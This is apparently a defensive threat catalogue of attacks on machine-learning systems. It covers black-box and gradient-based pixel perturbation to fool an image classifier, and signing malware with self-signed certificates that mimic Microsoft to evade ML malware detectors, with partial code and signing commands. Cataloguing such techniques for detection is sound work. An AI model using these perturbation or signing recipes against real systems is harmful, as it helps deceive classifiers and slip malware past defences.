- **Technique**: The attacker perturbs pixels in the input image by iteratively modifying small blocks or individual pixels and querying the prediction API to observe changes in classification confidence. Techniques include sliding a colored block across the image to find regions that increase the target class score, sequentially probing pixels and keeping those that improve the score, and randomly spraying pixels with feedback to retain beneficial changes. These perturbations create adversarial examples that cause the model to misclassify the image.
- **Pattern**: `load_image → perturb_pixels (sliding/sequential/random) → predict → keep_perturbations_if_score_increases → repeat_until_threshold`
- **Indicators**:
  - `High volume of prediction API calls with slightly modified images`
  - `Repeated pixel-level modifications with feedback loops`
  - `Use of sliding window or random pixel perturbations`
  - `Image inputs with visible block artifacts or subtle pixel changes`
- **Code Example**:
  ```
  def find_best_pixels(image):
    attempts = 0
    initial_score = float(model.predict(image))
    step_size = 2
    block_size = 2
    delta_mid = np.ones([1, block_size,block_size, 3]) * 128/255.
    best_score = 1e-100
    run_image = image
    for i in range(70, NUM_PX-block_size+1, step_size):
        for j in range(0, NUM_PX-block_size+1,step_size):
            temp_image = np.copy(run_image)
            temp_image[0, i:i+block_size, j:j+block_size] = delta_mid
            current
  ...
  ```
- **Why Malicious**: This behavior is malicious because it intentionally manipulates inputs to cause incorrect model predictions, potentially undermining the integrity of ML-based systems.
- **How to Distinguish**: Legitimate users typically do not perform systematic pixel-level perturbations combined with iterative API calls aimed at increasing a specific class prediction score.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-perturbation-external/

---
## [118bbf5af5cb] To create adversarial examples by randomly perturbing pixels in an image to incr

- **Layer**: both
- **Goal**: To create adversarial examples by randomly perturbing pixels in an image to increase the likelihood of misclassification by the model.
- **Technique**: The attacker randomly selects pixels in the image and modifies their values, then queries the prediction API to check if the perturbation increases the target class confidence. If the score improves, the change is kept; otherwise, it is discarded. This process is repeated iteratively until the prediction confidence surpasses a threshold, effectively generating an adversarial example.
- **Pattern**: `load_image → random_pixel_perturbation → predict → keep_if_score_increases → repeat_until_threshold`
- **Indicators**:
  - `Large number of prediction API calls with random pixel modifications`
  - `Iterative feedback loop retaining only beneficial perturbations`
  - `Image inputs with scattered pixel changes`
  - `API call patterns showing random coordinate selection for perturbations`
- **Code Example**:
  ```
  def find_best_pixels_random(image):
    initial_score = float(model.predict(image))
    block_size = 1
    delta_mid = np.ones([1, block_size,block_size, 3])
    best_score = 1e-100
    run_image = image
    for count in range(4000):
        i = np.random.randint(0,128-block_size)
        j = np.random.randint(0,128-block_size)
        temp_image = np.copy(run_image)
        temp_image[0, i:i+block_size, j:j+block_size] = delta_mid * 0
        current_score = float(model.predict(temp_i
  ...
  ```
- **Why Malicious**: This behavior is malicious because it manipulates inputs to deceive the model into incorrect classifications, potentially bypassing security or validation mechanisms.
- **How to Distinguish**: Legitimate usage rarely involves random pixel-level perturbations combined with iterative API calls aimed at increasing a specific prediction score.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-perturbation-external/

---
## [7aaf86408c6a] To efficiently generate adversarial examples by applying gradient-based optimiza

- **Layer**: both
- **Goal**: To efficiently generate adversarial examples by applying gradient-based optimization to perturb an image so that a model misclassifies it with high confidence.
- **Technique**: Using a machine learning optimizer (e.g., Adam) and gradient information from the model, the attacker iteratively adjusts a perturbation tensor added to the original image. The process uses gradient ascent on the loss function to maximize the model's confidence in the target class. The perturbations are clipped to maintain valid image pixel ranges, and after several iterations, the resulting adversarial example causes the model to misclassify the input with high confidence.
- **Pattern**: `load_image → initialize_perturbation → for iterations: compute_gradient → update_perturbation → clip_perturbation → predict → repeat`
- **Indicators**:
  - `Use of gradient computation APIs (e.g., TensorFlow GradientTape)`
  - `Repeated model predictions combined with gradient-based updates`
  - `Presence of optimizer objects (e.g., Adam optimizer) in code`
  - `Iterative perturbation of image tensors with clipping`
- **Code Example**:
  ```
  shadowbunny = load_image("shadowbunny.png")
initial_score = model.predict(shadowbunny)
image_tensor = tf.constant(shadowbunny, dtype=tf.float32)
delta = tf.Variable(tf.zeros_like(image_tensor), trainable=True)
optimizer = tf.keras.optimizers.Adam(learning_rate=0.0008)
loss_object = tf.keras.losses.BinaryCrossentropy()
best_score = 0
for round in range(40):
    with tf.GradientTape() as tape:
        tape.watch(image_tensor)
        candidate = image_tensor + delta
        candidate = t
  ...
  ```
- **Why Malicious**: This behavior is malicious because it exploits model gradients to craft inputs that cause incorrect predictions, potentially bypassing ML-based defenses or controls.
- **How to Distinguish**: Legitimate users typically do not perform gradient-based iterative perturbations on inputs aimed at increasing misclassification confidence.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-perturbation-external/

---
## [1d3209dcbd8c] Bypass machine learning-based malware detection models while preserving malware 

- **Layer**: code
- **Goal**: Bypass machine learning-based malware detection models while preserving malware functionality.
- **Technique**: The attacker modifies malware binaries by applying Authenticode code signing using a self-signed certificate that mimics legitimate Microsoft signing attributes. This involves generating a self-signed code signing certificate with Microsoft-related subject and friendly names, exporting it to a portable format, and then signing the malware binaries using tools like osslsigncode on Linux. The signing process adds a digital signature and associated metadata (including long strings with keywords like 'Microsoft', 'Defender', 'Smart', 'Azure') to the binary, which significantly alters the binary's features used by ML models, resulting in a drastic reduction in malware detection scores while keeping the malware operational.
- **Pattern**: `generate_self_signed_cert → export_cert_and_key → sign_binary_with_cert → malware_execution`
- **Indicators**:
  - `New-SelfSignedCertificate -Type CodeSigningCert -Subject "Microsoft Corporation"`
  - `osslsigncode sign -h sha512 -n "Defender Protection Safe Smart Browsing Microsoft Azure Testing..."`
  - `presence of Authenticode signature in PE binaries`
  - `large increase in binary size due to signature`
  - `use of self-signed certificates with Microsoft-related strings`
- **Code Example**:
  ```
  $cert = New-SelfSignedCertificate -Type CodeSigningCert -Subject "Microsoft Corporation" -FriendlyName "Microsoft Authenticode" -CertStoreLocation Cert:\CurrentUser\My

openssl pkcs12 -in authenticode.pfx -nocerts -nodes -out key.pem
openssl rsa -in key.pem -outform PVK -pvk-strong -out authenticode.pvk
openssl pkcs12 -in authenticode.pfx -nokeys -nodes -out cert.pem
openssl crl2pkcs7 -nocrl -certfile cert.pem -outform DER -out authenticode.spc

def sign(filename_to_sign):
    signed_f
  ...
  ```
- **Why Malicious**: This behavior is malicious because it is used to evade detection by ML-based malware classifiers by adding deceptive digital signatures that alter feature extraction without removing malicious payloads.
- **How to Distinguish**: Legitimate code signing typically uses certificates issued by trusted certificate authorities and not self-signed certificates with suspiciously long or repeated Microsoft-related strings; also, legitimate software is usually signed during build/release processes, not dynamically on Linux hosts with self-generated certs.
- **Source**: https://embracethered.com/blog/posts/2020/microsoft-machine-learning-security-evasion-competition/

---
